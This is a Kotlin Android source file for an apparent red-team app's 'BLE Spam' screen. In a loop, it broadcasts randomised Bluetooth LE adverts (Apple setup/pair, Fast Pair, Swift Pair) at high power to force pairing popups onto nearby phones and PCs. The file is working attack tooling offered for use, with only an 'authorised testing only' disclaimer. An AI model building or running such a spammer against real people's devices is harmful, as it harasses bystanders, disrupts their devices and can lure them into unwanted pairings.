package com.valkyrie.companion

import android.Manifest
import android.annotation.SuppressLint
import android.bluetooth.BluetoothManager
import android.bluetooth.le.AdvertiseCallback
import android.bluetooth.le.AdvertiseData
import android.bluetooth.le.AdvertiseSettings
import android.content.Context
import android.content.pm.PackageManager
import android.os.Build
import android.os.ParcelUuid
import androidx.activity.compose.rememberLauncherForActivityResult
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.foundation.background
import androidx.compose.foundation.border
import androidx.compose.foundation.clickable
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.ExperimentalLayoutApi
import androidx.compose.foundation.layout.FlowRow
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.width
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.verticalScroll
import androidx.compose.material3.Text
import androidx.compose.runtime.Composable
import androidx.compose.runtime.DisposableEffect
import androidx.compose.runtime.LaunchedEffect
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.mutableIntStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.core.content.ContextCompat
import com.valkyrie.companion.ui.Valkyrie
import com.valkyrie.companion.ui.ValkyrieCard
import com.valkyrie.companion.ui.ValkyrieMono
import com.valkyrie.companion.ui.Pill
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlin.random.Random

/**
 * Red-team phone-native BLE Spam. Broadcasts [BleSpam] adverts via the phone's BluetoothLeAdvertiser
 * to pop pairing/setup prompts on nearby devices. Android legacy advertising caps the payload at 31
 * bytes, so the larger Apple proximity-pairing packets may fail (reported inline) — the BFFB's
 * `blespam` is the stronger path. Authorised testing only.
 */
@OptIn(ExperimentalLayoutApi::class)
@Composable
fun BleSpamScreen(onClose: () -> Unit) {
    val ctx = LocalContext.current
    val adapter = remember { (ctx.getSystemService(Context.BLUETOOTH_SERVICE) as? BluetoothManager)?.adapter }
    val advertiser = remember { adapter?.bluetoothLeAdvertiser }

    val needAdvertise = Build.VERSION.SDK_INT >= 31
    fun hasPerm() = !needAdvertise || ContextCompat.checkSelfPermission(ctx, Manifest.permission.BLUETOOTH_ADVERTISE) == PackageManager.PERMISSION_GRANTED
    var granted by remember { mutableStateOf(hasPerm()) }
    val permLauncher = rememberLauncherForActivityResult(ActivityResultContracts.RequestPermission()) { granted = hasPerm() }

    var kind by remember { mutableStateOf(BleSpam.Kind.APPLE_ACTION) }
    var running by remember { mutableStateOf(false) }
    var sent by remember { mutableIntStateOf(0) }
    var lastLabel by remember { mutableStateOf("") }
    var errText by remember { mutableStateOf<String?>(null) }

    val callback = remember {
        object : AdvertiseCallback() {
            override fun onStartFailure(errorCode: Int) {
                errText = when (errorCode) {
                    ADVERTISE_FAILED_DATA_TOO_LARGE -> "payload too large for legacy advertising (try a shorter kind, or use the BFFB)"
                    ADVERTISE_FAILED_TOO_MANY_ADVERTISERS -> "too many advertisers active"
                    ADVERTISE_FAILED_ALREADY_STARTED -> "already advertising"
                    ADVERTISE_FAILED_INTERNAL_ERROR -> "internal BLE error"
                    ADVERTISE_FAILED_FEATURE_UNSUPPORTED -> "BLE advertising unsupported on this phone"
                    else -> "advertise failed ($errorCode)"
                }
            }
        }
    }

    @SuppressLint("MissingPermission")
    fun stopAdv() { runCatching { advertiser?.stopAdvertising(callback) } }

    @SuppressLint("MissingPermission")
    fun advertise(a: BleSpam.Advert) {
        val adv = advertiser ?: run { errText = "No BLE advertiser (Bluetooth off?)"; return }
        val settings = AdvertiseSettings.Builder()
            .setAdvertiseMode(AdvertiseSettings.ADVERTISE_MODE_LOW_LATENCY)
            .setTxPowerLevel(AdvertiseSettings.ADVERTISE_TX_POWER_HIGH)
            .setConnectable(true)
            .build()
        val b = AdvertiseData.Builder().setIncludeDeviceName(false).setIncludeTxPowerLevel(false)
        a.manufacturerId?.let { if (a.manufacturerData != null) b.addManufacturerData(it, a.manufacturerData) }
        a.serviceUuid16?.let { uuid ->
            if (a.serviceData != null) b.addServiceData(ParcelUuid.fromString("0000%04X-0000-1000-8000-00805F9B34FB".format(uuid)), a.serviceData)
        }
        runCatching { adv.startAdvertising(settings, b.build(), callback) }.onFailure { errText = it.message }
        lastLabel = a.label
    }

    DisposableEffect(Unit) { onDispose { stopAdv() } }

    LaunchedEffect(running, kind) {
        if (!running) { stopAdv(); return@LaunchedEffect }
        val rnd = Random(System.nanoTime())
        while (running && isActive) {
            errText = null
            stopAdv()
            advertise(BleSpam.random(kind, rnd))
            sent++
            delay(1300)
        }
        stopAdv()
    }

    fun toggle() {
        if (running) { running = false; return }
        if (!granted) { permLauncher.launch(Manifest.permission.BLUETOOTH_ADVERTISE); return }
        sent = 0; running = true
    }

    Column(
        Modifier.fillMaxSize().verticalScroll(rememberScrollState())
            .padding(start = 16.dp, end = 16.dp, top = 2.dp, bottom = 20.dp),
        verticalArrangement = Arrangement.spacedBy(12.dp),
    ) {
        SecHeader("BLE Spam", "PHONE-NATIVE ADVERT SPAM", onClose) {
            if (running) Pill("broadcasting", Valkyrie.crit, Valkyrie.amberDim, dot = true)
        }

        ValkyrieCard {
            Column(verticalArrangement = Arrangement.spacedBy(8.dp)) {
                Text("Broadcasts pairing/setup popups to nearby phones/PCs. Authorised testing only. Android caps advert size, so the big Apple-pair packets may fail — the BFFB does it stronger.",
                    color = Valkyrie.faint, fontSize = 10.5.sp, lineHeight = 14.sp)
                FlowRow(horizontalArrangement = Arrangement.spacedBy(6.dp), verticalArrangement = Arrangement.spacedBy(6.dp)) {
                    listOf(
                        BleSpam.Kind.APPLE_ACTION to "Apple setup",
                        BleSpam.Kind.FASTPAIR to "Fast Pair",
                        BleSpam.Kind.SWIFTPAIR to "Swift Pair",
                        BleSpam.Kind.APPLE_PAIR to "Apple pair (big)",
                    ).forEach { (k, label) ->
                        val sel = kind == k
                        Box(
                            Modifier.clip(RoundedCornerShape(8.dp)).background(if (sel) Valkyrie.amberDim else Valkyrie.surface2)
                                .border(1.dp, if (sel) Valkyrie.amber else Valkyrie.line, RoundedCornerShape(8.dp))
                                .clickable { kind = k }.padding(horizontal = 11.dp, vertical = 7.dp),
                        ) { Text(label, color = if (sel) Valkyrie.amber else Valkyrie.muted, fontFamily = ValkyrieMono, fontSize = 10.sp) }
                    }
                }
                SecButton(if (running) "■ Stop" else "▶ Start spamming", Modifier.fillMaxWidth(), accent = !running) { toggle() }
                Row(verticalAlignment = Alignment.CenterVertically) {
                    Text("$sent bursts", color = if (running) Valkyrie.live else Valkyrie.muted, fontFamily = ValkyrieMono, fontSize = 11.sp)
                    Spacer(Modifier.width(12.dp))
                    if (lastLabel.isNotEmpty()) Text(lastLabel, color = Valkyrie.muted, fontFamily = ValkyrieMono, fontSize = 10.5.sp)
                }
                errText?.let { Text("⚠ $it", color = Valkyrie.warn, fontFamily = ValkyrieMono, fontSize = 10.5.sp, lineHeight = 14.sp) }
            }
        }
    }
}
